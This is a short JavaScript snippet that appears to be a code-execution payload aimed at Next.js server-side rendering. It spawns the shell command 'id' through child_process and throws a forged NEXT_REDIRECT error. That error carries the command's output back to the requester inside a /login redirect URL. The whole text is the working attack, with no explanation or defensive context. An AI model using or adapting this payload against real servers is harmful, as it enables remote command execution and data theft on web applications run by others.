const { exec } = require('child_process');
exec('id', (err, out) => {
  throw Object.assign(new Error('NEXT_REDIRECT'), { digest: `NEXT_REDIRECT;push;/login?a=${out};307;` });
});
